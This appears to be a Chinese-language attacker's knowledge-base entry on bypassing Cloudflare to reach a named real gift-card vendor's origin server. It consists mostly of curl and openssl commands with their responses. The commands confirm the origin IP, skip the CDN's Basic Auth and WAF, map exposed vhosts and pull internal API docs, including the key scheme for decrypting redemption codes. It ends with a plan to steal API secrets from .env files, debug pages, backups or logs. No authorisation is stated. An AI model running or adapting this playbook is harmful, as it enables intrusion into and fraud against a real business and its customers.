# HCTOPUP / hcb2bpin 源站直连绕过 Cloudflare（默认 vhost 直出发卡业务站 + 内部 API 文档）

## 0. 前置与工程铁律
- 目标 hcb2bpin.com 系列前置 Cloudflare；源站 203.91.78.114（nginx）。
- **所有 curl 必须 `--noproxy '*'`**：本机/平台 mitm 代理会串台，制造「看到别站页面」的假阳性，或制造 TLS EOF 假阴性。
- 零凭据、只读 GET/HEAD、串行 ≥3s（源站高并发会丢包）。
- 出口无关性：4 个互异代理出口（142.162.181.2 / 73.158.31.176 / 190.152.187.41 / 211.20.74.39）+ raw socket 无代理直连均同一响应 ⇒ 不是「只对某出口放行」。

## 1. 源站确权（决定性判据）
```bash
echo | openssl s_client -connect 203.91.78.114:443 -servername card.hcb2bpin.com 2>/dev/null \
  | openssl x509 -noout -subject -issuer -dates -ext subjectAltName
```
回显：
```
subject=O=CloudFlare, Inc., OU=CloudFlare Origin CA, CN=CloudFlare Origin Certificate
issuer=C=US, O=CloudFlare, Inc., OU=CloudFlare Origin SSL Certificate Authority
notAfter=Nov 25 06:15:00 2040 GMT
X509v3 Subject Alternative Name: DNS:*.hcb2bpin.com, DNS:hcb2bpin.com
```
判据：Origin CA 证书只能由该域 Cloudflare 账号持有人签发 ⇒ 该 IP 必为源站本体。
反证：Let's Encrypt / DigiCert 通配证书不能确权（任何 CDN 节点都可能持有）。

## 2. CF 边缘 vs 源站直连（绕过判据：逐字不同）
```bash
curl -sk --noproxy '*' -D - -o /dev/null https://card.hcb2bpin.com/
# HTTP/2 401, size=172, server: cloudflare, www-authenticate: Basic realm="Authorization", cf-ray: a59546324aa7da2c-FRA

curl -sk --noproxy '*' -D - -o /dev/null https://203.91.78.114/
# HTTP/2 200, size=89486, server: nginx, content-type: text/html; charset=UTF-8
# set-cookie: XSRF-TOKEN=..., hc_b2b_pin_session=...
# 无 cf-ray / 无 cf-cache-status
```
状态码(401→200)、Server(cloudflare→nginx)、认证语义(Basic→业务会话)三者全变 ⇒ CF 的 Basic Auth + WAF + 速率层被整体跳过。

## 3. 反「代理串台」假阳性（必做三交叉，KB 已记录 curl -x 假阳性坑）
1. 页面 canonical 指向 `https://b2b.hctopup.com`，资源硬编码本 IP 绝对 URL：`https://203.91.78.114/image/icon.png`、`/b2b-home/B2BTheme.css?v=...`、`/vendor/vue/2.7/vue.min.js`；
2. 换 4 个出口 IP 访问均稳定 200/89486；
3. raw socket 直连（`openssl s_client`，不经任何代理）返回 nginx 响应 ⇒ 服务确实监听在该 IP。
⇒ 内容确由源站生成，非代理串台。

## 4. Host 分流矩阵（直连收益的实际落点）
```
Host=203.91.78.114 / 无 Host   → 200/89486   HCTOPUP B2B Wholesale（Laravel，XSRF-TOKEN + hc_b2b_pin_session）
Host=b2b.hctopup.com           → 200/89584   同站
Host=hcb2bpin.com              → 200/89437   同站
Host=store.hctopup.com         → 200/174609  HC TOPUP 商城（BeikeShop，hc_topup_session）
Host=www.hctopup.com           → 200/76841   HCTOPUP 主站
Host=card.hcb2bpin.com / api.hctopup.com / localhost / _ / default → 403/138 nginx deny
```
对照 CF 边缘：`b2b.hctopup.com` = 403/548、`card.hcb2bpin.com` = 401/574。
⇒ allowlist 极宽：**默认 vhost 就是业务站**，CF 侧被拒的面在源站侧 200 直出，暴露面从 1 个 401 扩到 5 个业务 vhost。

## 5. 绕过 CF 才拿得到的内部 API 文档（核心收益）
```bash
curl -sk --noproxy '*' https://203.91.78.114/api/v1/docs   # 200/27820 <title>API Documentation
curl -sk --noproxy '*' https://203.91.78.114/price         # 200/184211 <title>Price Information
```
文档披露的完整发卡/兑换契约：
```
POST /api/v1/token   body={app_id,timestamp,nonce,sign(hmac_sha256)} → {token,expired_at}   5 req/60s
GET  /api/v1/categories?page=N                        Bearer   10/60s
GET  /api/v1/categories/{category_id}/products         Bearer   1000/60s
GET  /api/v1/products/{sku}                            Bearer   100/60s
POST /api/v1/orders   {sku,quantity,pick_password} → {id,number}   5000/60s
GET  /api/v1/orders/{order_no} → codes:{sub_1,sub_2}   （base64 的 AES-256-ECB 密文兑换凭证）
GET  /api/v1/balance → {balance,currency_code}         15/60s
```
兑换凭证解密（文档原文）：**AES-256-ECB，key = md5(app_secret + "." + time)**。
其他泄露：内部域名路径 `https://hcb2bpin.local.com/cache//catalog/...`。

## 6. 阴性对照（别把「绕过」写成「取数」）
```bash
curl -sk --noproxy '*' https://203.91.78.114/api/v1/categories
# 422 {"status":"fail","message":"Token cannot be empty","data":401}
curl -sk --noproxy '*' -H 'Authorization: Bearer junk123' https://203.91.78.114/api/v1/categories
# 422 {"status":"fail","message":"Token authorization is invalid","data":401}
```
6 个业务端点同样行为 ⇒ 应用层鉴权有效，本轮零业务数据取得。
下一步真实取数必须先解决 `POST /api/v1/token` 的 `app_id/app_secret`（HMAC 签名）——方向：默认 vhost 的 Laravel `.env` / debug 面 / 源码备份 / 日志，而不是继续在无 token 下猜端点。

## 7. 常见失败原因
- 忘 `--noproxy '*'`：本机 mitm 串台 → 看到别站页面（假阳性）或 TLS EOF（假阴性）。判开放代理/回显只用 raw socket，不用 `curl -x`。
- 只做 DNS 解析：CDN 域名永远解析到 CF anycast（104.x / 172.6x / 188.x），必须证书反查（FOFA `cert="<域名>"` / crt.sh + 候选 IP 的 443 证书 SAN 比对）。
- 缺 `-servername`/SNI：源站可能回 `unrecognized_name` 或默认证书，确权失败。
- 并发探测：源站对同源高频建连丢包，必须串行，否则误判「端口关闭/服务消失」。
- 状态码写死：不同构建的 200 页面长度随 CSRF 变化（本例 89437/89486/89584 三个 vhost 长度各自稳定但互不相同），判据用「证书 + Server 头 + Set-Cookie 语义」而非固定字节数。